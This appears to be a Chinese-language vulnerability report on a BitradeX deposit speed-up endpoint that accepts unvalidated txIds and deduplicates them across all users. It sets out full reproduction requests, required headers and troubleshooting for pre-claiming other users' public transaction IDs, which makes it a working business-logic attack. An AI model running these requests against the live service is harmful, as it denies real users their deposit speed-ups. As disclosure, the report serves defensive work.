# BitradeX 充值加速申请 txId 无校验 + 全局去重可抢占（业务逻辑 DoS）

## 1. 接口与前置

- 入口：`POST https://www.bitradex.ai/v1/spot/wallet/deposit-speed/apply`（`app.bitradex.ai` 同后端同路径）
- 鉴权：任意普通用户（accountLevel=1）未过期 `Authorization: Bearer <accessToken>`
- 必带头：`check_agent: app_traffic`、`device: app`，建议移动端 UA + `lang: en` / `client-lang: en` / `client-ip: <公网IP>`
- 禁止头：`user-id` / `account-id` / `tenant-id`（网关头名黑名单，非空即回 499 Illegal request）
- 直连：`requests` 用 `trust_env=False`，`curl` 用 `--noproxy '*'`（本机代理会改写回包）
- 节流：串行 ≥2–3s

请求体只有三个字段：`currencyId`、`relationId`、`txId`。已知有效币种/网络对：

| 币种 | currencyId | relationId |
|---|---|---|
| USDT | 11 | 22 |
| BTC | 2 | 5 |

对不匹配 → `{"code":1,"msg":"CURRENCY_001"}`。

## 2. 复现步骤（实测回包）

### 步骤 1：任意随机字符串作为 txId 直接受理

```http
POST /v1/spot/wallet/deposit-speed/apply HTTP/1.1
Host: www.bitradex.ai
Authorization: Bearer <84731335175 token>
check_agent: app_traffic
Content-Type: application/json

{"currencyId":11,"relationId":22,"txId":"dacf763d3b1e4c0f8a2b6d9e5f7c1a4b8d2e6f0a3c5b7d9e1f2a4c6b8d0e1f3a"}
```

```http
HTTP 200 {"code":0,"msg":"success","data":null,"ts":1794552468297}
```

非 hex、3 字符、任意字符串同样受理（早期 POC：`"abc"`、`"deadbeef"` 均 code:0）——服务端无长度/十六进制/链上存在性/归属校验。

### 步骤 2：同 txId 原样重放 → 全局去重

```http
POST /v1/spot/wallet/deposit-speed/apply HTTP/1.1
Host: www.bitradex.ai
Authorization: Bearer <84731335175 token>
check_agent: app_traffic
Content-Type: application/json

{同步骤 1 的 txId 原样重放}
```

```http
HTTP 200 {"code":1,"msg":"DEPOSIT_009","msgInfo":null,"data":null,"ts":1795199183785}
```

### 步骤 3：跨用户全局性（去重键只有 txId）

早期 POC 账号已认领的 `txId="abc"`，在本号提交同样被拦：

```http
POST /v1/spot/wallet/deposit-speed/apply HTTP/1.1
Host: www.bitradex.ai
Authorization: Bearer <84731335175 token>
check_agent: app_traffic
Content-Type: application/json

{"currencyId":2,"relationId":5,"txId":"abc"}
```

```http
HTTP 200 {"code":1,"msg":"DEPOSIT_009","msgInfo":null,"data":null}
```

同任务早期 POC（2026-11-04，app.bitradex.ai）的对照：uid 79623283352 提交 `"deadbeef"` → `{"code":0,"msg":"success"}`；uid 71901469787 再提交同一 `"deadbeef"` → `{"code":1,"msg":"DEPOSIT_009"}`。→ 去重键只含 txId，不含 userId，任何账号都可探测任意 txId 是否已被认领。

### 步骤 4：大小写不归一（只 trim，不 case-fold）

已认领 `"abc"` 后提交 `"ABC"` → `{"code":0,"msg":"success"}`，再次提交 `"ABC"` → `DEPOSIT_009`；而 `" abc"` / `"abc "` 会被 trim 后命中 DEPOSIT_009。→ 同一真实链上哈希可用大小写变体重复认领。

### 步骤 5：阴性对照——只认领，不入账

```http
GET /v1/spot/balance/balancesV2
Authorization: Bearer <84731335175 token>
check_agent: app_traffic
```

```http
{"code":0,"data":{"usdt":{"availableAmount":"0.00400000"}}}
```

配套回读：`GET /v1/future-u/user/compat/balance/list` → `{"code":0,"data":[]}`；`GET /v1/spot/wallet/deposit/history` → `totalCount=2`（仍为原有两笔 5U）。全部为 0 变动，说明该接口只是「认领口」，不是入账原语。

## 3. 判据

成立需同时满足：

1. 一个全新随机字符串作为 txId 提交 → `code:0 / msg:success`；
2. 同一 txId 原样重放 → `code:1 / msg:DEPOSIT_009`；
3. 另一账号提交该 txId → 同样 `DEPOSIT_009`（去重跨用户全局）。

注意：`code:0` 回包里的 `ts` 常是陈旧/固定桩值（早期 POC 固定 `1793272986733`；本轮 `1794552468297` 早于同批响应约 7.5 天），**不要用 ts 判断是否新写入**，以重放判据为准。

## 4. 影响与定级边界

- 链上 txId 在区块链浏览器公开可见，攻击者可在真实用户提交「快速充值」申请前抢先认领其 txId，使该用户的加速申请恒被 `DEPOSIT_009` 拒绝 → 快速到账通道 DoS。
- 附带能力：任意 txId 是否已被平台认领的 oracle；同一真实哈希的大小写变体重复认领；可污染加速审核队列。
- 本接口不产生任何余额/充值记录变动，故资金影响未证实。若后台 `/admin/deposit-speed/audit/{id}` 仅按 txId 匹配链上交易而不校验收款地址归属，则可能升级为资金错配——该点未验证，不作为本条目结论。

## 5. 常见失败原因

| 现象 | 原因 |
|---|---|
| `499 Illegal request` | 带了 `user-id` / `account-id` / `tenant-id` 头 |
| `401 Token expire.` | token 失效或非 App 会话 |
| `CURRENCY_001` | `currencyId` / `relationId` 对不匹配（用 11/22 或 2/5） |
| “新” txId 也回 `DEPOSIT_009` | 该串已被他人/历史测试认领——这正是漏洞生效，不是接口故障 |
| `code:0` 但 `ts` 很旧 | 桩式成功响应；用原样重放确认是否已落库 |
